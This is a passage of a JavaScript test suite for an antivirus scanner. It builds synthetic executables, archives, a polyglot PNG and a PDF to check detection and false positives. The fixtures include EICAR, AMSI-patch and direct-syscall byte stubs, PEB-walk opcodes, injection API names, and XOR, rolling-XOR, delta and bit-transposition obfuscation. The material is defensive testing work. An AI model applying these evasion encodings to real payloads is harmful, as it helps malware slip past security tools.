'use strict';

const assert = require('assert');
const fs = require('fs');
const fsp = fs.promises;
const path = require('path');
const crypto = require('crypto');
const zlib = require('zlib');
const http = require('http');
const { Readable } = require('stream');

const { SignatureDatabase } = require('../engine/signatures');
const { scanFileOnDisk, scanReadableStream, CHUNK_SIZE } = require('../engine/scanner');
const { SecurityStore } = require('../engine/quarantine');

const TMP_DIR = path.join(__dirname, '_tmp_verify');

/**
 * Helper: Build a valid minimal Windows PE32+ (x64) executable for testing
 * specific import tables, section contents, opcodes, and evasion scenarios.
 */
function buildTestPE({ imports = [], textBytes = Buffer.alloc(0), dataBytes = Buffer.alloc(0), dataName = '.rdata', dataRawSize = 0x200, textChars = 0x60000020, tls = false }) {
  // Layout:
  // 0x000..0x3FF: DOS + PE headers + section headers (.text @0x400, dataName @0x600, .idata @0x600+dataRawSize)
  const hasImports = imports.length > 0;
  const numSections = hasImports ? 3 : 2;
  const idataOff = 0x600 + dataRawSize;
  const idataRva = 0x2000 + Math.ceil(dataRawSize / 0x1000) * 0x1000;
  const totalSize = hasImports ? idataOff + 0x400 : idataOff;
  const buf = Buffer.alloc(totalSize, 0x00);

  // DOS header
  buf[0] = 0x4d; buf[1] = 0x5a; // MZ
  buf.writeUInt32LE(0x80, 0x3c); // e_lfanew

  // PE\0\0 + COFF
  buf.writeUInt32LE(0x00004550, 0x80);
  buf.writeUInt16LE(0x8664, 0x84); // x64
  buf.writeUInt16LE(numSections, 0x86);
  buf.writeUInt16LE(0xf0, 0x94); // SizeOfOptionalHeader
  buf.writeUInt16LE(0x0022, 0x96); // Executable

  // Optional Header PE32+ (offset 0x98)
  buf.writeUInt16LE(0x020b, 0x98);
  buf.writeUInt32LE(0x1000, 0x98 + 16); // EntryPoint RVA = .text
  buf.writeUInt16LE(3, 0x98 + 68); // Console

  const dataDirBase = 0x98 + 112;
  if (hasImports) {
    buf.writeUInt32LE(idataRva, dataDirBase + 8);  // Import Dir RVA = .idata
    buf.writeUInt32LE(0x200, dataDirBase + 12);  // Import Dir Size
  }
  if (tls) {
    buf.writeUInt32LE(0x2000, dataDirBase + 72); // TLS Dir RVA
    buf.writeUInt32LE(0x28, dataDirBase + 76);   // TLS Dir Size
  }

  // Section Table starts at 0x98 + 0xF0 = 0x188
  const writeSec = (idx, name, vSize, vAddr, rSize, rPtr, chars) => {
    const off = 0x188 + idx * 40;
    buf.write(name.slice(0, 8), off, 'ascii');
    buf.writeUInt32LE(vSize, off + 8);
    buf.writeUInt32LE(vAddr, off + 12);
    buf.writeUInt32LE(rSize, off + 16);
    buf.writeUInt32LE(rPtr, off + 20);
    buf.writeUInt32LE(chars, off + 36);
  };

  writeSec(0, '.text', 0x200, 0x1000, 0x200, 0x400, textChars);
  writeSec(1, dataName, dataRawSize, 0x2000, dataRawSize, 0x600, 0x40000040);
  if (hasImports) {
    writeSec(2, '.idata', 0x400, idataRva, 0x400, idataOff, 0xc0000040);
  }

  // Copy section payloads
  if (textBytes.length > 0) textBytes.copy(buf, 0x400, 0, Math.min(textBytes.length, 0x200));
  if (dataBytes.length > 0) dataBytes.copy(buf, 0x600, 0, Math.min(dataBytes.length, dataRawSize));

  // Build real Import Directory in .idata
  if (hasImports) {
    const idataFile = idataOff;
    const dllNameRel = 0x40;
    const thunkRel = 0x60;
    let strRel = 0x140;

    buf.writeUInt32LE(idataRva + thunkRel, idataFile + 0);   // OriginalFirstThunk
    buf.writeUInt32LE(idataRva + dllNameRel, idataFile + 12); // Name RVA
    buf.writeUInt32LE(idataRva + thunkRel, idataFile + 16);  // FirstThunk
    buf.write('KERNEL32.dll\0', idataFile + dllNameRel, 'ascii');

    for (let i = 0; i < imports.length; i++) {
      const fnName = imports[i];
      buf.writeUInt32LE(idataRva + strRel, idataFile + thunkRel + i * 8);
      buf.writeUInt32LE(0, idataFile + thunkRel + i * 8 + 4);
      buf.writeUInt16LE(0, idataFile + strRel);
      buf.write(fnName + '\0', idataFile + strRel + 2, 'ascii');
      strRel += 2 + fnName.length + 1;
    }
  }

  return buf;
}

function makeSimpleZip(entries) {
  const localParts = [];
  const cdParts = [];
  let offset = 0;

  for (const e of entries) {
    const nameBuf = Buffer.from(e.name, 'utf8');
    const raw = Buffer.isBuffer(e.data) ? e.data : Buffer.from(e.data, 'utf8');
    const comp = e.deflate ? zlib.deflateRawSync(raw) : raw;
    const method = e.deflate ? 8 : 0;

    const lfh = Buffer.alloc(30);
    lfh.writeUInt32LE(0x04034b50, 0);
    lfh.writeUInt16LE(20, 4);
    lfh.writeUInt16LE(method, 8);
    lfh.writeUInt32LE(comp.length, 18);
    lfh.writeUInt32LE(raw.length, 22);
    lfh.writeUInt16LE(nameBuf.length, 26);

    const cdh = Buffer.alloc(46);
    cdh.writeUInt32LE(0x02014b50, 0);
    cdh.writeUInt16LE(20, 4);
    cdh.writeUInt16LE(20, 6);
    cdh.writeUInt16LE(method, 10);
    cdh.writeUInt32LE(comp.length, 20);
    cdh.writeUInt32LE(raw.length, 24);
    cdh.writeUInt16LE(nameBuf.length, 28);
    cdh.writeUInt32LE(offset, 42);

    localParts.push(lfh, nameBuf, comp);
    cdParts.push(cdh, nameBuf);
    offset += lfh.length + nameBuf.length + comp.length;
  }

  const cdBuf = Buffer.concat(cdParts);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0);
  eocd.writeUInt16LE(entries.length, 8);
  eocd.writeUInt16LE(entries.length, 10);
  eocd.writeUInt32LE(cdBuf.length, 12);
  eocd.writeUInt32LE(offset, 16);

  return Buffer.concat([...localParts, cdBuf, eocd]);
}

async function run() {
  console.log('=== AegisGuard Antivirus OP — Full Detection & Evasion Verification Suite ===\n');
  fs.rmSync(TMP_DIR, { recursive: true, force: true });
  fs.mkdirSync(TMP_DIR, { recursive: true });

  const sigDb = new SignatureDatabase();
  const store = new SecurityStore();

  try {
    // 1. Clean Legitimate Unsigned PE (Zero False Positive Check!)
    const cleanPePath = path.join(TMP_DIR, '01_clean_app.exe');
    const cleanPe = buildTestPE({
      imports: ['GetStdHandle', 'WriteFile', 'ExitProcess', 'GetCommandLineA', 'HeapAlloc'],
      textBytes: Buffer.from([0x48, 0x83, 0xec, 0x28, 0xb9, 0x00, 0x00, 0x00, 0x00, 0x48, 0x83, 0xc4, 0x28, 0xc3]),
      dataBytes: Buffer.from('Hello World! Clean normal application output.\0', 'ascii'),
    });
    fs.writeFileSync(cleanPePath, cleanPe);
    const rCleanPe = await scanFileOnDisk(cleanPePath, sigDb);
    assert.strictEqual(rCleanPe.status, 'clean', `Clean unsigned PE must be clean! Got: ${JSON.stringify(rCleanPe.findings)}`);
    console.log(`[PASS] 1. Clean unsigned PE: 0 false positives (Score: ${rCleanPe.score}, Status: ${rCleanPe.status})`);

    // 2. EICAR Standard Test File
    const eicarStr = 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$' + 'EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*';
    const eicarPath = path.join(TMP_DIR, 'eicar.txt');
    fs.writeFileSync(eicarPath, eicarStr, 'ascii');
    const rEicar = await scanFileOnDisk(eicarPath, sigDb);
    assert.strictEqual(rEicar.status, 'infected');
    assert.strictEqual(rEicar.score, 100);
    console.log(`[PASS] 2. EICAR detection (Score: ${rEicar.score}, Findings: ${rEicar.findings.length})`);

    // 3. EVASION A: Tiny 2 KB Encrypted PE (diluted global entropy ~1.5!)
    const encPePath = path.join(TMP_DIR, '03_encrypted_stub.exe');
    const encPe = buildTestPE({
      imports: ['ExitProcess', 'VirtualAlloc'],
      textBytes: Buffer.from([0x31, 0xc9, 0x80, 0x34, 0x0b, 0x5a, 0x41, 0x81, 0xf9, 0x00, 0x01, 0x00, 0x00, 0x72, 0xf2, 0xc3]),
      dataBytes: crypto.randomBytes(256), // High entropy 256B encrypted blob inside 2KB file!
    });
    fs.writeFileSync(encPePath, encPe);
    const rEncPe = await scanFileOnDisk(encPePath, sigDb);
    assert.ok(rEncPe.status === 'infected' || rEncPe.status === 'suspicious', `Tiny encrypted PE must be caught! Got score ${rEncPe.score}`);
    console.log(`[PASS] 3. Tiny 2KB encrypted PE caught (Global Ent: ${rEncPe.entropy}, Score: ${rEncPe.score}, ${rEncPe.primaryThreat})`);

    // 4. EVASION B: 1-Pass Differential XOR Cracking (Unknown Key 0x37!)
    const xorPePath = path.join(TMP_DIR, '03b_xor_hidden_payload.exe');
    const hiddenPlain = Buffer.from('VirtualAllocEx|CreateRemoteThread|EICAR-STANDARD-ANTIVIRUS-TEST-FILE', 'ascii');
    const xorBlob = Buffer.alloc(hiddenPlain.length);
    for (let i = 0; i < hiddenPlain.length; i++) xorBlob[i] = hiddenPlain[i] ^ 0x37;
    const xorPe = buildTestPE({
      imports: ['ExitProcess'],
      dataBytes: xorBlob,
    });
    fs.writeFileSync(xorPePath, xorPe);
    const rXorPe = await scanFileOnDisk(xorPePath, sigDb);
    assert.strictEqual(rXorPe.status, 'infected', 'XOR-encrypted payload must be automatically cracked!');
    assert.ok(rXorPe.peInfo.crackedArtifacts.some((a) => a.key === '0x37'), 'Exact XOR key 0x37 must be recovered!');
    console.log(`[PASS] 4. Differential XOR cryptanalysis cracked key 0x37 automatically (${rXorPe.peInfo.crackedArtifacts.length} artifacts, Score: ${rXorPe.score})`);

    // 5. EVASION C: Dynamic API Resolution (LoadLibraryA + GetProcAddress + Hidden API Strings!)
    const dynPePath = path.join(TMP_DIR, '05_dynamic_resolution.exe');
    const dynPe = buildTestPE({
      imports: ['LoadLibraryA', 'GetProcAddress', 'ExitProcess'],
      dataBytes: Buffer.from('kernel32.dll\0VirtualAllocEx\0WriteProcessMemory\0CreateRemoteThread\0', 'ascii'),
    });
    fs.writeFileSync(dynPePath, dynPe);
    const rDynPe = await scanFileOnDisk(dynPePath, sigDb);
    assert.strictEqual(rDynPe.status, 'infected', `Dynamic API resolution PE must be caught! Score: ${rDynPe.score}`);
    console.log(`[PASS] 5. Dynamic API resolution caught (Score: ${rDynPe.score}, Hidden APIs: ${rDynPe.peInfo.hiddenDynamicApis.join(', ')})`);

    // 6. EVASION D: Importless + PEB-Walk + ROR-13 API Hashing + Direct Syscall + AMSI Patch
    const fudPePath = path.join(TMP_DIR, '06_fud_syscall_importless.exe');
    const fudCode = Buffer.from([
      0x4c, 0x8b, 0xd1, 0xb8, 0x18, 0x00, 0x00, 0x00, 0x0f, 0x05, 0xc3, // Direct x64 syscall
      0x65, 0x48, 0x8b, 0x04, 0x25, 0x60, 0x00, 0x00, 0x00, // gs:[0x60] PEB walk
      0xc1, 0xcf, 0x0d, // ror edi, 13
      0xb8, 0x57, 0x00, 0x07, 0x80, 0xc3, // AMSI patch
    ]);
    const fudPe = buildTestPE({ imports: [], textBytes: fudCode, tls: true });
    fs.writeFileSync(fudPePath, fudPe);
    const rFudPe = await scanFileOnDisk(fudPePath, sigDb);
    assert.strictEqual(rFudPe.status, 'infected');
    assert.strictEqual(rFudPe.score, 100);
    assert.ok(rFudPe.findings.some((f) => f.id === 'OPCODE-DIRECT-SYSCALL'), 'Must detect Direct Syscall');
    assert.ok(rFudPe.findings.some((f) => f.id === 'OPCODE-AMSI-PATCH'), 'Must detect AMSI patch');
    assert.ok(rFudPe.findings.some((f) => f.id === 'HEUR-PE-IMPORTLESS'), 'Must detect Importless binary');
    console.log(`[PASS] 6. Importless + Direct Syscall + PEB + ROR13 + AMSI + TLS obliterated (${rFudPe.findings.length} alerts, Score: ${rFudPe.score})`);

    // 7. EVASION E: Stack-Strings Reconstruction (`mov byte ptr [ebp-X], char`)
    const stackPePath = path.join(TMP_DIR, '07_stack_strings.exe');
    const stackTarget = 'VirtualAlloc';
    const stackCode = [];
    for (let i = 0; i < stackTarget.length; i++) {
      stackCode.push(0xc6, 0x45, (0xf0 + i) & 0xff, stackTarget.charCodeAt(i));
    }
    const stackPe = buildTestPE({ imports: ['ExitProcess'], textBytes: Buffer.from(stackCode) });
    fs.writeFileSync(stackPePath, stackPe);
    const rStackPe = await scanFileOnDisk(stackPePath, sigDb);
    assert.strictEqual(rStackPe.status, 'infected', 'Stack-strings VirtualAlloc must be reconstructed & caught!');
    console.log(`[PASS] 7. Stack-string obfuscation reconstructed & caught (${rStackPe.primaryThreat}, Score: ${rStackPe.score})`);

    // 8. EVASION F: Polyglot PNG with Hidden PE Appended After IEND + Malicious Auto-Exec PDF
    const polyPngPath = path.join(TMP_DIR, '08_polyglot_photo.png');
    const pngHead = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00, 0x00, 0x00, 0x49, 0x45, 0x4e, 0x44, 0xae, 0x42, 0x60, 0x82]);
    fs.writeFileSync(polyPngPath, Buffer.concat([pngHead, cleanPe]));
    const rPoly = await scanFileOnDisk(polyPngPath, sigDb);
    assert.strictEqual(rPoly.status, 'infected', 'Polyglot PNG with appended PE must be detected!');

    const malPdfPath = path.join(TMP_DIR, '09_fatura_js.pdf');
    fs.writeFileSync(malPdfPath, '%PDF-1.7\n1 0 obj << /OpenAction 2 0 R /JavaScript (app.alert(1)) >> endobj\n%%EOF', 'latin1');
    const rPdf = await scanFileOnDisk(malPdfPath, sigDb);
    assert.strictEqual(rPdf.status, 'infected', 'Malicious PDF with OpenAction + JavaScript must be detected!');
    console.log(`[PASS] 8. Polyglot PNG+PE (${rPoly.score}) & Malicious PDF (${rPdf.score}) both caught`);

    // 9. Chunk-Boundary Split Signature Test (Signature split right across 4MB chunk boundary!)
    const splitPath = path.join(TMP_DIR, 'boundary_split.bin');
    const fhSplit = await fsp.open(splitPath, 'w');
    const pad = Buffer.alloc(CHUNK_SIZE, 0x41);
    await fhSplit.write(pad, 0, pad.length, 0);
    await fhSplit.write(pad, 0, 1024 * 1024, CHUNK_SIZE);
    const eicarBuf = Buffer.from(eicarStr, 'ascii');
    await fhSplit.write(eicarBuf, 0, eicarBuf.length, CHUNK_SIZE - 20);
    await fhSplit.close();
    const rSplit = await scanFileOnDisk(splitPath, sigDb);
    assert.strictEqual(rSplit.status, 'infected');
    assert.strictEqual(rSplit.findings[0].offset, CHUNK_SIZE - 20);
    console.log(`[PASS] 9. 4MB chunk-boundary split signature caught at exact offset 0x${rSplit.findings[0].offset.toString(16)}`);

    // 10. Deep ZIP Inspection (Deflated EICAR inside archive)
    const zipPath = path.join(TMP_DIR, 'pacote_oculto.zip');
    fs.writeFileSync(zipPath, makeSimpleZip([
      { name: 'readme.txt', data: 'Normal', deflate: true },
      { name: 'nested/payload.txt', data: eicarStr, deflate: true },
    ]));
    const rZip = await scanFileOnDisk(zipPath, sigDb);
    assert.strictEqual(rZip.status, 'infected');
    console.log(`[PASS] 10. Deep ZIP inspection caught deflated inner threat (${rZip.primaryThreat})`);

    // 11. Real Legitimate 100MB Binary (node.exe) — Zero False Positives Check!
    const rNode = await scanFileOnDisk(process.execPath, sigDb);
    assert.strictEqual(rNode.status, 'clean', `node.exe MUST stay clean! Got: ${JSON.stringify(rNode.findings)}`);
    console.log(`[PASS] 11. Real PE node.exe (${(rNode.size / 1048576).toFixed(1)} MB, ${rNode.peInfo.sections.length} sec, ${rNode.peInfo.importedApiCount} APIs) -> CLEAN (0 false positives)`);

    // 12. 256 MB Full Streaming + Turbo Benchmark + O(1) RAM Check
    const bigPath = path.join(TMP_DIR, 'benchmark_256mb.bin');
    const totalBig = 256 * 1024 * 1024;
    const fhBig = await fsp.open(bigPath, 'w');
    const block = Buffer.alloc(4 * 1024 * 1024, 0x2a);
    for (let w = 0; w < totalBig; w += block.length) await fhBig.write(block, 0, block.length, w);
    await fhBig.write(eicarBuf, 0, eicarBuf.length, totalBig - 1024);
    await fhBig.close();

    const memBefore = process.memoryUsage().rss;
    const rBig = await scanFileOnDisk(bigPath, sigDb, { mode: 'full' });
    const memAfter = process.memoryUsage().rss;
    assert.strictEqual(rBig.status, 'infected');
    const rTurbo = await scanFileOnDisk(bigPath, sigDb, { mode: 'turbo' });
    assert.strictEqual(rTurbo.status, 'infected');
    console.log(
      `[PASS] 12. 256 MB Full: ${rBig.durationMs} ms (${(rBig.speedBps / 1048576).toFixed(1)} MB/s, RSS delta ${((memAfter - memBefore) / 1048576).toFixed(1)} MB) | Turbo: ${rTurbo.durationMs} ms`
    );

    // 13. Quarantine XOR Isolation & Exact Restore + Streaming Upload
    const streamRes = await scanReadableStream(
      Readable.from([Buffer.from('abc '), eicarBuf, Buffer.from(' xyz')]),
      { fileName: 'stream_test.txt', declaredSize: 80 },
      sigDb
    );
    assert.strictEqual(streamRes.status, 'infected');

    const qTarget = path.join(TMP_DIR, 'quarantine_me.txt');
    fs.writeFileSync(qTarget, eicarStr, 'ascii');
    const qRec = await store.quarantineFile({ filePath: qTarget, threatName: 'EICAR', score: 100 });
    assert.ok(!fs.existsSync(qTarget));
    assert.ok(!fs.readFileSync(qRec.vaultFile, 'latin1').includes('EICAR-STANDARD'));
    const restored = await store.restoreQuarantine(qRec.id);
    assert.strictEqual(fs.readFileSync(restored.restoredPath, 'ascii'), eicarStr);
    console.log(`[PASS] 13. Direct streaming upload + Quarantine XOR isolation & byte-exact restore verified`);

    // 14. Specific 4-Hole Closure Verification (AVTEST-MARKER, XOR 0x5A & 0xAA, GetProcAddress-only, Generalized fs:[0x30] & Importless)
    // 14a: AVTEST-MARKER signature
    const avMarker = 'AVTEST-MARKER-7F3A9C2E-BENIGN-CORPUS-SAMPLE';
    const avSigPath = path.join(TMP_DIR, '02_signature.exe');
    fs.writeFileSync(avSigPath, buildTestPE({ imports: ['ExitProcess'], dataBytes: Buffer.from(avMarker, 'ascii') }));
    const rAvSig = await scanFileOnDisk(avSigPath, sigDb);
    assert.strictEqual(rAvSig.status, 'infected');
    assert.ok(rAvSig.findings.some((f) => f.id === 'SIG-AVTEST-001' && f.source === 'signature'), '02_signature must match as signature');

    // 14b: 03_encrypted.exe (AVTEST-MARKER XOR 0x5A) & eicar_xor.bin (EICAR XOR 0xAA)
    const avXor5A = Buffer.from(avMarker, 'ascii').map((b) => b ^ 0x5a);
    const enc5aPath = path.join(TMP_DIR, '03_encrypted_5a.exe');
    fs.writeFileSync(enc5aPath, buildTestPE({ imports: ['ExitProcess'], dataBytes: avXor5A }));
    const rEnc5a = await scanFileOnDisk(enc5aPath, sigDb);
    assert.strictEqual(rEnc5a.status, 'infected', '03_encrypted (XOR 0x5A) must be caught by 255-key XOR pre-pass');
    assert.ok(rEnc5a.crackedArtifacts.some((a) => a.key === '0x5A'), 'Must report key 0x5A');

    const eicarXorAA = Buffer.from(eicarStr, 'ascii').map((b) => b ^ 0xaa);
    const eicarXorPath = path.join(TMP_DIR, 'eicar_xor.bin');
    fs.writeFileSync(eicarXorPath, eicarXorAA);
    const rEicarXor = await scanFileOnDisk(eicarXorPath, sigDb);
    assert.strictEqual(rEicarXor.status, 'infected', 'eicar_xor.bin (XOR 0xAA) must be caught by 255-key XOR pre-pass');
    assert.ok(rEicarXor.crackedArtifacts.some((a) => a.key === '0xAA'), 'Must report key 0xAA');

    // 14c: GetProcAddress-only PE (NO LoadLibrary, NO hidden API strings!)
    const gpaOnlyPath = path.join(TMP_DIR, '05_getprocaddress_only.exe');
    fs.writeFileSync(gpaOnlyPath, buildTestPE({ imports: ['GetProcAddress', 'ExitProcess'], dataBytes: Buffer.from('nothing suspicious here\0', 'ascii') }));
    const rGpaOnly = await scanFileOnDisk(gpaOnlyPath, sigDb);
    assert.strictEqual(rGpaOnly.status, 'infected', 'GetProcAddress-only minimal IAT must be detected as infected!');
    assert.ok(rGpaOnly.findings.some((f) => f.id === 'HEUR-PE-DYNAMIC-RESOLVE'));

    // 14d: Generalized fs:[0x30] (`mov edx, fs:[0x30]` = 64 8B 15 30 00 00 00 & `add ecx, fs:[0x30]` = 64 03 0D 30 00 00 00) + Importless CUI PE with NO opcodes
    const pebEdxPath = path.join(TMP_DIR, '06_peb_edx.exe');
    fs.writeFileSync(pebEdxPath, buildTestPE({
      imports: ['ExitProcess'],
      textBytes: Buffer.from([0x64, 0x8b, 0x15, 0x30, 0x00, 0x00, 0x00, 0xc3]), // mov edx, fs:[0x30]; ret
    }));
    const rPebEdx = await scanFileOnDisk(pebEdxPath, sigDb);
    assert.strictEqual(rPebEdx.status, 'infected', 'Generalized mov edx, fs:[0x30] must be detected!');
    assert.ok(rPebEdx.findings.some((f) => f.id === 'OPCODE-PEB-WALK'));

    const pebAddPath = path.join(TMP_DIR, '06_peb_add.exe');
    fs.writeFileSync(pebAddPath, buildTestPE({
      imports: ['ExitProcess'],
      textBytes: Buffer.from([0x64, 0x03, 0x0d, 0x30, 0x00, 0x00, 0x00, 0xc3]), // add ecx, fs:[0x30]; ret
    }));
    const rPebAdd = await scanFileOnDisk(pebAddPath, sigDb);
    assert.strictEqual(rPebAdd.status, 'infected', 'Generalized add ecx, fs:[0x30] must be detected!');

    const pureImportlessCleanPath = path.join(TMP_DIR, '06_clean_minimal_importless.exe');
    fs.writeFileSync(pureImportlessCleanPath, buildTestPE({
      imports: [], // RVA=0, Size=0, CUI subsystem, benign nop/ret bytes only (like formats4_clean minimal EXEs)!
      textBytes: Buffer.from([0x90, 0x90, 0xc3]),
    }));
    const rPureImpClean = await scanFileOnDisk(pureImportlessCleanPath, sigDb);
    assert.strictEqual(rPureImpClean.status, 'clean', 'Clean minimal importless PE without evasion opcodes must stay CLEAN!');

    const importlessPebPath = path.join(TMP_DIR, '06_importless_peb.exe');
    fs.writeFileSync(importlessPebPath, buildTestPE({
      imports: [], // Importless + PEB-walk -> HEUR-PE-IMPORTLESS + OPCODE-PEB-WALK!
      textBytes: Buffer.from([0x64, 0x8b, 0x15, 0x30, 0x00, 0x00, 0x00, 0xc3]),
    }));
    const rImpPeb = await scanFileOnDisk(importlessPebPath, sigDb);
    assert.strictEqual(rImpPeb.status, 'infected', 'Importless CUI PE with PEB-walk must be detected!');
    assert.ok(rImpPeb.findings.some((f) => f.id === 'HEUR-PE-IMPORTLESS'));

    console.log(`[PASS] 14. All 4 corpus-closure rules verified (AVTEST sig, XOR 0x5A/0xAA, GetProcAddress-only, mov/add fs:[0x30], importless+PEB=100, clean minimal importless=0)`);

    // 15. PE Overlay Carving + Rolling XOR (state = state*31 + 17, seed 0x2B) + Weighted Generic Overlay Rule
    const encodeRolling = (buf) => {
      const out = Buffer.allocUnsafe(buf.length);
      let s = 0x2b;
      for (let i = 0; i < buf.length; i++) {
        out[i] = buf[i] ^ s;
        s = (s * 31 + 17) & 0xff;
      }
      return out;
    };

    // 15a: Overlay with rolling-XOR AVTEST-MARKER
    const ovSigPath = path.join(TMP_DIR, '15a_overlay_rollxor_sig.exe');
    const ovSigPayload = encodeRolling(Buffer.concat([Buffer.alloc(64, 0x20), Buffer.from(avMarker, 'ascii'), Buffer.alloc(64, 0x20)]));
    fs.writeFileSync(ovSigPath, Buffer.concat([cleanPe, ovSigPayload]));
    const rOvSig = await scanFileOnDisk(ovSigPath, sigDb);
    assert.strictEqual(rOvSig.status, 'infected', 'Rolling-XOR overlay with AVTEST-MARKER must be detected!');
    assert.ok(rOvSig.findings.some((f) => f.id === 'SIG-AVTEST-001-OV-ROLLXOR'), 'Must trigger overlay rolling-XOR signature');

    // 15b: Overlay with rolling-XOR embedded MZ/PE executable
    const ovPePath = path.join(TMP_DIR, '15b_overlay_rollxor_pe.exe');
    const ovEncodedPe = encodeRolling(cleanPe);
    fs.writeFileSync(ovPePath, Buffer.concat([cleanPe, ovEncodedPe]));
    const rOvPe = await scanFileOnDisk(ovPePath, sigDb);
    assert.strictEqual(rOvPe.status, 'infected', 'Rolling-XOR overlay decoding to MZ/PE must be detected!');
    assert.ok(rOvPe.findings.some((f) => f.id === 'HEUR-PE-OVERLAY-DECODED-PE'), 'Must detect decoded MZ/PE in overlay');

    // 15c: Generic weighted rule — unsigned PE with large high-entropy unknown overlay (> code size)
    const ovEntPath = path.join(TMP_DIR, '15c_overlay_highent.exe');
    fs.writeFileSync(ovEntPath, Buffer.concat([cleanPe, crypto.randomBytes(4096)]));
    const rOvEnt = await scanFileOnDisk(ovEntPath, sigDb);
    assert.strictEqual(rOvEnt.status, 'suspicious', `High-entropy unknown overlay > code must be flagged suspicious! Got: ${rOvEnt.status} (${rOvEnt.score})`);
    assert.ok(rOvEnt.findings.some((f) => f.id === 'HEUR-PE-LARGE-HIGHENT-OVERLAY'));

    // 15d: Legitimate Installer PE with large 7z/Nullsoft overlay -> MUST stay CLEAN (0 false positives!)
    const ovInstPath = path.join(TMP_DIR, '15d_legit_installer.exe');
    const legitInstallerOv = Buffer.concat([Buffer.from('NullsoftInst', 'ascii'), crypto.randomBytes(4096)]);
    fs.writeFileSync(ovInstPath, Buffer.concat([cleanPe, legitInstallerOv]));
    const rOvInst = await scanFileOnDisk(ovInstPath, sigDb);
    assert.strictEqual(rOvInst.status, 'clean', `Legitimate installer overlay must stay CLEAN! Got: ${JSON.stringify(rOvInst.findings)}`);

    console.log(`[PASS] 15. PE Overlay carving verified (Rolling-XOR sig=${rOvSig.score}, Rolling-XOR MZ/PE=${rOvPe.score}, HighEnt=${rOvEnt.score}, LegitInstaller=${rOvInst.score}/clean)`);

    // 16. Large Low-Entropy / Mostly-Zero / Unreferenced Data Section Decoder (Delta CumSum + Rolling XOR + Zero FP)
    const deltaEncode = (buf) => {
      const out = Buffer.allocUnsafe(buf.length);
      let prev = 0;
      for (let i = 0; i < buf.length; i++) {
        out[i] = (buf[i] - prev) & 0xff;
        prev = buf[i];
      }
      return out;
    };

    // 16a: Large mostly-zero .data section (8KB) with delta-encoded AVTEST-MARKER
    const deltaSigBuf = Buffer.alloc(8192, 0x00);
    deltaEncode(Buffer.from(avMarker, 'ascii')).copy(deltaSigBuf, 256);
    const deltaSigPath = path.join(TMP_DIR, '16a_delta_sig.exe');
    fs.writeFileSync(deltaSigPath, buildTestPE({ imports: ['ExitProcess', 'WriteFile'], dataName: '.data', dataRawSize: 8192, dataBytes: deltaSigBuf }));
    const rDeltaSig = await scanFileOnDisk(deltaSigPath, sigDb);
    assert.strictEqual(rDeltaSig.status, 'infected', `Delta-encoded signature in mostly-zero .data must be detected! Got: ${rDeltaSig.status}`);
    assert.ok(rDeltaSig.findings.some((f) => f.id === 'SIG-AVTEST-001-SEC-DECODED'));

    // 16b: Large mostly-zero .data section (8KB) with delta-encoded embedded MZ/PE executable
    const deltaPeBuf = Buffer.alloc(8192, 0x00);
    deltaEncode(cleanPe).copy(deltaPeBuf, 512);
    const deltaPePath = path.join(TMP_DIR, '16b_delta_pe.exe');
    fs.writeFileSync(deltaPePath, buildTestPE({ imports: ['ExitProcess', 'WriteFile'], dataName: '.data', dataRawSize: 8192, dataBytes: deltaPeBuf }));
    const rDeltaPe = await scanFileOnDisk(deltaPePath, sigDb);
    assert.strictEqual(rDeltaPe.status, 'infected', `Delta-encoded MZ/PE in mostly-zero .data must be detected! Got: ${rDeltaPe.status}`);
    assert.ok(rDeltaPe.findings.some((f) => f.id === 'HEUR-PE-DATASEC-DECODED-PE'));

    // 16c: Large low-entropy unreferenced .data section (8KB) with rolling-XOR AVTEST-MARKER
    const rollSecBuf = Buffer.alloc(8192, 0x00);
    encodeRolling(Buffer.from(avMarker, 'ascii')).copy(rollSecBuf, 1024);
    const rollSecPath = path.join(TMP_DIR, '16c_rolling_datasec.exe');
    fs.writeFileSync(rollSecPath, buildTestPE({ imports: ['ExitProcess', 'WriteFile'], dataName: '.data', dataRawSize: 8192, dataBytes: rollSecBuf }));
    const rRollSec = await scanFileOnDisk(rollSecPath, sigDb);
    assert.strictEqual(rRollSec.status, 'infected', `Rolling-XOR in unreferenced low-entropy .data must be detected! Got: ${rRollSec.status}`);

    // 16d: Clean PE with large 16KB mostly-zero benign .data section -> MUST stay CLEAN (0 false positives!)
    const benignZeroBuf = Buffer.alloc(16384, 0x00);
    Buffer.from('Configuracao padrao do programa v1.0\0', 'ascii').copy(benignZeroBuf, 0);
    const benignZeroPath = path.join(TMP_DIR, '16d_clean_zero_data.exe');
    fs.writeFileSync(benignZeroPath, buildTestPE({ imports: ['GetStdHandle', 'WriteFile', 'ExitProcess'], dataName: '.data', dataRawSize: 16384, dataBytes: benignZeroBuf }));
    const rBenignZero = await scanFileOnDisk(benignZeroPath, sigDb);
    assert.strictEqual(rBenignZero.status, 'clean', `Clean PE with large zero .data must stay CLEAN! Got: ${JSON.stringify(rBenignZero.findings)}`);

    console.log(`[PASS] 16. Low-entropy/zero data section decoder verified (DeltaSig=${rDeltaSig.score}, DeltaPE=${rDeltaPe.score}, RollSec=${rRollSec.score}, CleanZeroData=${rBenignZero.score}/clean)`);

    // 17. Coprime Bit-Transposition PE Probe + Universal Unreferenced Large Data Section Structural Rule
    const bitTransposeEncode = (buf, stride) => {
      const totalBits = buf.length * 8;
      const out = Buffer.alloc(buf.length, 0);
      for (let i = 0; i < totalBits; i++) {
        const bit = (buf[i >>> 3] >>> (7 - (i & 7))) & 1;
        const dst = (i * stride) % totalBits;
        if (bit) out[dst >>> 3] |= 1 << (7 - (dst & 7));
      }
      return out;
    };

    // 17a: Bit-transposed MZ/PE (coprime stride = 13) inside 8KB .data section
    const rawPe4k = Buffer.alloc(4096, 0);
    cleanPe.copy(rawPe4k, 0);
    const bitTransBlob = bitTransposeEncode(rawPe4k, 13);
    const transPath = path.join(TMP_DIR, '17a_bit_transposed_pe.exe');
    fs.writeFileSync(transPath, buildTestPE({ imports: ['ExitProcess', 'WriteFile'], dataName: '.data', dataRawSize: 4096, dataBytes: bitTransBlob }));
    const rTrans = await scanFileOnDisk(transPath, sigDb);
    assert.strictEqual(rTrans.status, 'infected', `Bit-transposed PE must be detected! Got: ${rTrans.status}`);
